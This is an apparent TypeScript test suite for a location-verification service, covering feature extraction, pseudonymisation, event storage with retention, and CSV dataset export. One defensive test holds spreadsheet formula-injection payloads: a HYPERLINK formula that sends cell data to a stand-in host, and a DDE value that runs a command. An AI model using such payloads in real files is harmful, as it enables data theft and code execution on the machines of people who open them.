import assert from 'node:assert/strict';
import { appendFileSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, test } from 'node:test';
import { parseEvidence } from '../src/evidence/validate.ts';
import { buildDataset, cellOf, columnsOf, evaluate, toCsv } from '../src/events/dataset.ts';
import { extractFeatures, locationCell, networkPrefix, Pseudonymizer, type FeatureInput } from '../src/events/features.ts';
import type { OutcomeEvent, VerificationEvent } from '../src/events/model.ts';
import { eventFileName, InMemoryEventStore, JsonlEventStore, listEventFiles, readEventFiles } from '../src/events/store.ts';
import { silentLogger } from '../src/observability/log.ts';
import { Metrics } from '../src/observability/metrics.ts';
import { selectFix } from '../src/risk/context.ts';
import { resolvePolicy } from '../src/risk/policy.ts';
import { readVector } from './helpers/vectors.ts';

const DAY = 86_400_000;
const T = Date.parse('2026-11-20T12:00:00Z');

function featureInput(sample: string, extra: Partial<FeatureInput> = {}): FeatureInput {
  const parsed = parseEvidence(Buffer.from(JSON.stringify(readVector(`evidence/${sample}`))));
  if (!parsed.ok) throw new Error(parsed.issues.join(';'));
  const e = parsed.evidence;
  return {
    evidence: e, level: 'standard', serverNowMs: e.collectedAtMs + 500,
    attestation: { status: 'unavailable', provider: 'none', reason: 'unsupported' },
    ipIntel: { country: 'VN', latitude: 21.03, longitude: 105.85, accuracyRadiusKm: 50, anonymizer: null },
    history: [], deviceCheck: null, previouslyAttested: false, selectedFix: selectFix(e, resolvePolicy('standard')),
    dimensionScores: { network: 15 }, ...extra,
  };
}

function verification(id: string, extra: Partial<VerificationEvent> = {}): VerificationEvent {
  return {
    type: 'verification', v: 1, id, tenant: 'alpha', at: T, platform: 'ios', app: 'com.example.geoapp', level: 'standard',
    decision: 'VERIFIED', reasons: [], assurance: 'attested', score: 0, signals: [], features: { loc_accuracy_m: 8 },
    keys: { install: 'ps_a', subject: null, network: 'ps_n', cell: '21.0,105.9' }, shadow: [], ...extra,
  };
}

function outcome(verificationId: string, label: OutcomeEvent['label'], receivedAt = T + DAY, extra: Partial<OutcomeEvent> = {}): OutcomeEvent {
  return { type: 'outcome', v: 1, verification: verificationId, tenant: 'alpha', label, category: null, source: 'manual_review', observedAt: receivedAt, receivedAt, ...extra };
}

describe('features', () => {
  test('a valid sample yields stable, typed features', () => {
    const f = extractFeatures(featureInput('ios-valid.json'));
    assert.equal(f['platform'], 'ios');
    assert.equal(f['loc_accuracy_m'], 8);
    assert.equal(f['loc_usable'], true);
    assert.equal(f['loc_simulated_any'], false);
    assert.equal(f['ip_known'], true);
    assert.equal(typeof f['ip_fix_distance_km'], 'number');
    assert.equal(f['att_status'], 'unavailable');
    assert.equal(f['dim_network'], 15);
    assert.equal(f['dim_location'], 0, 'every dimension is present, 0 when nothing fired');
    for (const [name, value] of Object.entries(f)) {
      assert.ok(value === null || ['number', 'string', 'boolean'].includes(typeof value), `${name} is a scalar`);
    }
  });

  test('no coordinates, install ID or IP survive into the features', () => {
    const input = featureInput('android-valid.json');
    const text = JSON.stringify(extractFeatures(input));
    const fix = input.evidence.location.fixes[0]!;
    assert.equal(text.includes(String(fix.latitude)), false);
    assert.equal(text.includes(String(fix.longitude)), false);
    assert.equal(text.includes(input.evidence.device.installId), false);
  });

  test('mock locations and history speed are captured', () => {
    const mock = extractFeatures(featureInput('android-mock-location.json'));
    assert.equal(mock['loc_simulated_any'], true);
    const input = featureInput('ios-valid.json');
    const f = extractFeatures({ ...input, history: [{ latitude: 10.776, longitude: 106.700, horizontalAccuracyM: 10, observedAtMs: input.serverNowMs - 3600_000 }] });
    assert.equal(f['hist_count'], 1);
    assert.ok((f['hist_last_km'] as number) > 1000, 'Saigon to Hanoi');
    assert.ok((f['hist_last_speed_mps'] as number) > 300, 'in an hour');
  });

  test('unavailable sections produce nulls, not guesses', () => {
    const f = extractFeatures(featureInput('ios-permission-denied.json', { ipIntel: null }));
    assert.equal(f['loc_usable'], false);
    assert.equal(f['loc_accuracy_m'], null);
    assert.equal(f['ip_fix_distance_km'], null);
    assert.equal(f['ip_known'], false);
  });
});

describe('pseudonymous keys', () => {
  const p = new Pseudonymizer(Buffer.alloc(32, 7));

  test('stable within a tenant, different across tenants, kinds and keys', () => {
    assert.equal(p.pseudonym('alpha', 'install', 'x'), p.pseudonym('alpha', 'install', 'x'));
    assert.notEqual(p.pseudonym('alpha', 'install', 'x'), p.pseudonym('beta', 'install', 'x'));
    assert.notEqual(p.pseudonym('alpha', 'install', 'x'), p.pseudonym('alpha', 'subject', 'x'));
    assert.notEqual(p.pseudonym('alpha', 'install', 'x'), new Pseudonymizer(Buffer.alloc(32, 8)).pseudonym('alpha', 'install', 'x'));
    assert.match(p.pseudonym('alpha', 'install', 'x'), /^ps_[A-Za-z0-9_-]{22}$/);
    assert.throws(() => new Pseudonymizer(Buffer.alloc(16)), /32 bytes/);
  });

  test('install IDs are case-insensitive; networks group by /24 and /48; cells are ~11 km', () => {
    const keys = (installId: string, clientIp: string) => p.keys('alpha', { installId, subject: null, clientIp, fix: null });
    assert.equal(keys('ABC', '192.0.2.10').install, keys('abc', '192.0.2.200').install);
    assert.equal(keys('a', '192.0.2.10').network, keys('a', '192.0.2.200').network);
    assert.notEqual(keys('a', '192.0.2.10').network, keys('a', '192.0.3.10').network);
    assert.equal(networkPrefix('2001:db8:1:2::1'), '2001:db8:1::/48');
    assert.equal(networkPrefix('192.0.2.77'), '192.0.2.0/24');
    assert.equal(networkPrefix(null), null);
    const fix = featureInput('ios-valid.json').selectedFix;
    assert.equal(locationCell(fix), '21.0,105.9');
    assert.equal(locationCell(null), null);
  });
});

describe('in-memory event store', () => {
  test('indexes verifications, expires them, and stays bounded', async () => {
    const store = new InMemoryEventStore({ retentionMs: 10 * DAY, maxEvents: 3 });
    store.recordVerification(verification('ver_aaaaaaaaaaaaaaaaaaaaaa'));
    assert.deepEqual(await store.verificationInfo('ver_aaaaaaaaaaaaaaaaaaaaaa'), { tenant: 'alpha', at: T });
    store.recordVerification(verification('ver_bbbbbbbbbbbbbbbbbbbbbb', { at: T + 5 * DAY }));
    await store.recordOutcome(outcome('ver_aaaaaaaaaaaaaaaaaaaaaa', 'fraud', T + 6 * DAY));
    store.sweep(T + 11 * DAY);
    assert.equal(await store.verificationInfo('ver_aaaaaaaaaaaaaaaaaaaaaa'), null, 'past retention');
    assert.ok(await store.verificationInfo('ver_bbbbbbbbbbbbbbbbbbbbbb'));
    for (const id of ['ver_cccccccccccccccccccccc', 'ver_dddddddddddddddddddddd', 'ver_eeeeeeeeeeeeeeeeeeeeee']) store.recordVerification(verification(id, { at: T + 7 * DAY }));
    assert.equal(store.all().length, 3, 'capped');
    assert.equal(await store.verificationInfo('ver_bbbbbbbbbbbbbbbbbbbbbb'), null, 'evicted with its index entry');
  });
});

describe('JSONL event store', () => {
  const open = (dir: string, nowMs = T, metrics = new Metrics()) =>
    new JsonlEventStore({ directory: dir, retentionMs: 30 * DAY, nowMs, logger: silentLogger, metrics });

  test('writes one file per UTC day, reads back, and rebuilds its index after a restart', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'geoverify-events-'));
    try {
      const store = open(dir);
      store.recordVerification(verification('ver_aaaaaaaaaaaaaaaaaaaaaa'));
      store.recordVerification(verification('ver_bbbbbbbbbbbbbbbbbbbbbb', { at: T + DAY }));
      await store.recordOutcome(outcome('ver_aaaaaaaaaaaaaaaaaaaaaa', 'fraud'));
      await store.flush();
      assert.deepEqual(listEventFiles(dir).map((f) => f.name), [eventFileName(T), eventFileName(T + DAY)]);

      appendFileSync(join(dir, eventFileName(T)), 'not json\n{"v":1,"type":"mystery","tenant":"x"}\n');
      let skipped = 0;
      const read = [];
      for await (const e of readEventFiles(dir, { onSkip: () => skipped++ })) read.push(e);
      assert.deepEqual(read.map((e) => e.type), ['verification', 'verification', 'outcome']);
      assert.equal(skipped, 2, 'malformed lines are skipped, not fatal');

      const reopened = open(dir, T + 2 * DAY);
      assert.deepEqual(await reopened.verificationInfo('ver_aaaaaaaaaaaaaaaaaaaaaa'), { tenant: 'alpha', at: T });
      assert.equal(await reopened.verificationInfo('ver_zzzzzzzzzzzzzzzzzzzzzz'), null);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('retention deletes whole day files once the whole day has expired', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'geoverify-events-'));
    try {
      writeFileSync(join(dir, eventFileName(T - 40 * DAY)), `${JSON.stringify(verification('ver_oldoldoldoldoldoldoldo', { at: T - 40 * DAY }))}\n`);
      writeFileSync(join(dir, 'unrelated.txt'), 'kept');
      const store = open(dir);
      assert.equal(await store.verificationInfo('ver_oldoldoldoldoldoldoldo'), null, 'not indexed: past retention');
      store.recordVerification(verification('ver_aaaaaaaaaaaaaaaaaaaaaa'));
      store.sweep(T);
      await store.flush();
      assert.deepEqual(listEventFiles(dir).map((f) => f.name), [eventFileName(T)]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('a failed write is counted and an outcome write rejects', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'geoverify-events-'));
    const metrics = new Metrics();
    const store = open(dir, T, metrics);
    await store.flush();
    rmSync(dir, { recursive: true, force: true });
    store.recordVerification(verification('ver_aaaaaaaaaaaaaaaaaaaaaa'));
    await assert.rejects(store.recordOutcome(outcome('ver_aaaaaaaaaaaaaaaaaaaaaa', 'fraud')));
    await store.flush();
    assert.match(metrics.render(), /geoverify_event_write_failures_total\{type="verification"\} 1/);
    assert.equal(await store.verificationInfo('ver_aaaaaaaaaaaaaaaaaaaaaa'), null, 'an unwritten verification cannot be labelled');
  });
});

describe('dataset', () => {
  const events = [
    verification('ver_aaaaaaaaaaaaaaaaaaaaaa', {
      decision: 'REJECTED', reasons: ['LOCATION_SIMULATED'],
      signals: [{ rule: 'location.simulated', dimension: 'location', action: 'reject', weight: 100, reason: 'LOCATION_SIMULATED' }],
      shadow: [{ model: 'm1', score: 90, decision: 'REJECTED' }],
    }),
    verification('ver_bbbbbbbbbbbbbbbbbbbbbb', { at: T + 1, features: { loc_accuracy_m: 5, note: 'a,"b"' }, shadow: [{ model: 'm1', score: 40, decision: 'SUSPICIOUS' }] }),
    verification('ver_cccccccccccccccccccccc', { at: T + 2, shadow: [{ model: 'm1', score: null, decision: null, error: 'boom' }] }),
    verification('ver_dddddddddddddddddddddd', { at: T + 3, tenant: 'beta' }),
    outcome('ver_aaaaaaaaaaaaaaaaaaaaaa', 'legitimate', T + DAY),
    outcome('ver_aaaaaaaaaaaaaaaaaaaaaa', 'fraud', T + 2 * DAY, { category: 'location_spoofing' }),
    outcome('ver_bbbbbbbbbbbbbbbbbbbbbb', 'legitimate'),
    outcome('ver_cccccccccccccccccccccc', 'fraud'),
    outcome('ver_dddddddddddddddddddddd', 'fraud', T + DAY, { tenant: 'alpha' }),
  ] as const;

  test('joins the latest outcome of the same tenant', () => {
    const rows = buildDataset(events);
    const byId = new Map(rows.map((r) => [r.event.id, r]));
    assert.equal(byId.get('ver_aaaaaaaaaaaaaaaaaaaaaa')!.cells['label'], 1, 'the correction wins');
    assert.equal(byId.get('ver_aaaaaaaaaaaaaaaaaaaaaa')!.cells['label_category'], 'location_spoofing');
    assert.equal(byId.get('ver_bbbbbbbbbbbbbbbbbbbbbb')!.cells['label'], 0);
    assert.equal(byId.get('ver_dddddddddddddddddddddd')!.outcome, null, "another tenant's label never applies");
    assert.equal(buildDataset(events, { tenant: 'beta' }).length, 1);
    assert.equal(buildDataset(events, { labelledOnly: true }).length, 3);
    assert.equal(buildDataset(events, { sinceMs: T + 2 }).length, 2);
  });

  test('columns are stable and the CSV is escaped', () => {
    const rows = buildDataset(events);
    const columns = columnsOf(rows);
    assert.deepEqual(columns.slice(0, 2), ['id', 'tenant']);
    assert.ok(columns.indexOf('r_location__simulated') < columns.indexOf('f_loc_accuracy_m'));
    assert.equal(cellOf(rows[1]!, 'r_location__simulated'), 0, 'a rule that did not fire is 0');
    const csv = toCsv(rows);
    assert.ok(csv.includes('"a,""b"""'));
    assert.equal(csv.trim().split('\n').length, rows.length + 1);
  });

  test('CSV cells that a spreadsheet would run as formulas stay text', () => {
    const rows = [{ cells: { id: 'e1', tenant: 'alpha', model: '=HYPERLINK("https://evil.example/?"&A2,"x")', v: "=cmd|' /C calc'!A0", s: '@SUM(1+1)', p: '+1', m: '-1', n: -70, ok: 'Pixel 8' } }];
    const csv = toCsv(rows as never, ['id', 'tenant', 'model', 'v', 's', 'p', 'm', 'n', 'ok']);
    const line = csv.trim().split('\n')[1]!;
    assert.equal(line, `e1,alpha,"'=HYPERLINK(""https://evil.example/?""&A2,""x"")","'=cmd|' /C calc'!A0","'@SUM(1+1)","'+1","'-1",-70,Pixel 8`);
  });

  test('evaluates the live decision and each shadow model on labelled rows', () => {
    const [live, m1] = evaluate(buildDataset(events));
    assert.deepEqual(
      { model: live!.model, tp: live!.truePositives, fp: live!.falsePositives, fn: live!.falseNegatives, tn: live!.trueNegatives },
      { model: 'live', tp: 1, fp: 0, fn: 1, tn: 1 },
    );
    assert.equal(live!.recall, 0.5);
    assert.deepEqual(
      { model: m1!.model, labelled: m1!.labelled, tp: m1!.truePositives, fp: m1!.falsePositives },
      { model: 'm1', labelled: 2, tp: 1, fp: 1 },
      'a failed shadow run is left out, not counted as a miss',
    );
    assert.equal(m1!.precision, 0.5);
  });
});
